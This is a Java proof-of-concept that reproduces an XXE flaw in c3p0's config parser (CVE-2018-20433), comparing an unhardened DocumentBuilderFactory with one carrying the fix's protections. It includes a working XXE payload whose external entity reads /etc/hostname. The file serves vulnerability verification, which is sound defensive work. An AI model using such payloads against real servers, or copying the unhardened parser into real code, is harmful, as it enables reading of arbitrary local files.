/**
 * Reproduction for GHSA-q485-j897-qc27 / CVE-2018-20433
 *
 * Demonstrates that C3P0ConfigXmlUtils.extractXmlConfigFromInputStream()
 * is vulnerable to XML External Entity (XXE) injection because it creates
 * a DocumentBuilderFactory with no security features set.
 *
 * The vulnerable code (src/java/com/mchange/v2/c3p0/cfg/C3P0ConfigXmlUtils.java,
 * lines 144-148):
 *
 *   public static C3P0Config extractXmlConfigFromInputStream(InputStream is) throws Exception {
 *       DocumentBuilderFactory fact = DocumentBuilderFactory.newInstance();
 *       DocumentBuilder db = fact.newDocumentBuilder();
 *       Document doc = db.parse( is );
 *       return extractConfigFromXmlDoc(doc);
 *   }
 *
 * No calls to setFeature(), setExpandEntityReferences(false), or any other
 * XXE mitigation are made on the factory.
 *
 * This reproduction does NOT require building c3p0 itself. It isolates the
 * exact same parsing pattern and shows entity resolution occurs.
 *
 * HOW TO RUN:
 *   cd repro/
 *   javac XXEReproduction.java && java XXEReproduction
 *
 * EXPECTED OUTPUT (vulnerable):
 *   [VULNERABLE] XXE entity was resolved. Content of /etc/hostname was read:
 *   <the hostname>
 *
 * If the parser were hardened (fix applied), you would see:
 *   [SAFE] XXE entity was NOT resolved (or parsing was blocked).
 */

import java.io.ByteArrayInputStream;
import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import javax.xml.parsers.DocumentBuilder;
import javax.xml.parsers.DocumentBuilderFactory;
import org.w3c.dom.Document;
import org.w3c.dom.Element;
import org.w3c.dom.NodeList;

public class XXEReproduction {

    // --- Simulates the VULNERABLE parsing path (pre-fix) ---
    // This mirrors C3P0ConfigXmlUtils.extractXmlConfigFromInputStream exactly:
    //   DocumentBuilderFactory fact = DocumentBuilderFactory.newInstance();
    //   DocumentBuilder db = fact.newDocumentBuilder();
    //   Document doc = db.parse(is);
    static Document parseVulnerable(InputStream is) throws Exception {
        DocumentBuilderFactory fact = DocumentBuilderFactory.newInstance();
        // NO security features set — this is the vulnerability
        DocumentBuilder db = fact.newDocumentBuilder();
        return db.parse(is);
    }

    // --- Simulates the FIXED parsing path (post-fix) ---
    static Document parseSecure(InputStream is) throws Exception {
        DocumentBuilderFactory fact = DocumentBuilderFactory.newInstance();
        // Apply the mitigations from the fix commit (7dfdda63):
        try { fact.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true); } catch (Exception ignored) {}
        try { fact.setFeature("http://xml.org/sax/features/external-general-entities", false); } catch (Exception ignored) {}
        try { fact.setFeature("http://xml.org/sax/features/external-parameter-entities", false); } catch (Exception ignored) {}
        try { fact.setFeature("http://apache.org/xml/features/nonvalidating/load-external-dtd", false); } catch (Exception ignored) {}
        fact.setXIncludeAware(false);
        fact.setExpandEntityReferences(false);
        DocumentBuilder db = fact.newDocumentBuilder();
        return db.parse(is);
    }

    public static void main(String[] args) {
        // Craft a c3p0-config.xml with an XXE payload that reads /etc/hostname.
        // In the real attack vector, an attacker who controls the c3p0-config.xml
        // file (loaded from classpath or via -Dcom.mchange.v2.c3p0.cfg.xml) can
        // exfiltrate arbitrary files from the server.
        String xxePayload =
            "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n" +
            "<!DOCTYPE c3p0-config [\n" +
            "  <!ENTITY xxe SYSTEM \"file:///etc/hostname\">\n" +
            "]>\n" +
            "<c3p0-config>\n" +
            "  <default-config>\n" +
            "    <property name=\"exfiltrated\">&xxe;</property>\n" +
            "  </default-config>\n" +
            "</c3p0-config>\n";

        System.out.println("=== GHSA-q485-j897-qc27 / CVE-2018-20433 XXE Reproduction ===\n");
        System.out.println("Payload XML:\n" + xxePayload);

        // --- Test 1: Vulnerable parser (mimics pre-fix code) ---
        System.out.println("--- Test 1: Vulnerable parser (no XXE protections) ---");
        try {
            InputStream is = new ByteArrayInputStream(xxePayload.getBytes(StandardCharsets.UTF_8));
            Document doc = parseVulnerable(is);
            String exfiltrated = extractPropertyValue(doc, "exfiltrated");
            if (exfiltrated != null && !exfiltrated.isEmpty() && !exfiltrated.equals("&xxe;")) {
                System.out.println("[VULNERABLE] XXE entity was resolved. Content of /etc/hostname was read:");
                System.out.println("  \"" + exfiltrated.trim() + "\"");
                System.out.println("  -> An attacker controlling c3p0-config.xml can read arbitrary local files.\n");
            } else {
                System.out.println("[UNEXPECTED] Entity was not resolved (parser may have built-in protections).\n");
            }
        } catch (Exception e) {
            System.out.println("[UNEXPECTED] Parsing failed: " + e.getMessage() + "\n");
        }

        // --- Test 2: Secure parser (mimics post-fix code) ---
        System.out.println("--- Test 2: Secure parser (with XXE protections from fix commit 7dfdda63) ---");
        try {
            InputStream is = new ByteArrayInputStream(xxePayload.getBytes(StandardCharsets.UTF_8));
            Document doc = parseSecure(is);
            String exfiltrated = extractPropertyValue(doc, "exfiltrated");
            System.out.println("[UNEXPECTED] Parsing succeeded despite protections. Value: " + exfiltrated + "\n");
        } catch (Exception e) {
            System.out.println("[SAFE] XXE entity was NOT resolved. Parser blocked DOCTYPE declaration:");
            System.out.println("  " + e.getMessage() + "\n");
        }

        System.out.println("=== Conclusion ===");
        System.out.println("The vulnerable DocumentBuilderFactory in extractXmlConfigFromInputStream()");
        System.out.println("allows XXE attacks. An attacker who can supply a malicious c3p0-config.xml");
        System.out.println("(via classpath or -Dcom.mchange.v2.c3p0.cfg.xml) can read arbitrary files.");
    }

    // Extract the text content of a <property name="..."> element from c3p0-config XML
    private static String extractPropertyValue(Document doc, String propName) {
        Element root = doc.getDocumentElement();
        NodeList configs = root.getElementsByTagName("default-config");
        if (configs.getLength() == 0) return null;
        Element config = (Element) configs.item(0);
        NodeList props = config.getElementsByTagName("property");
        for (int i = 0; i < props.getLength(); i++) {
            Element prop = (Element) props.item(i);
            if (propName.equals(prop.getAttribute("name"))) {
                return prop.getTextContent();
            }
        }
        return null;
    }
}
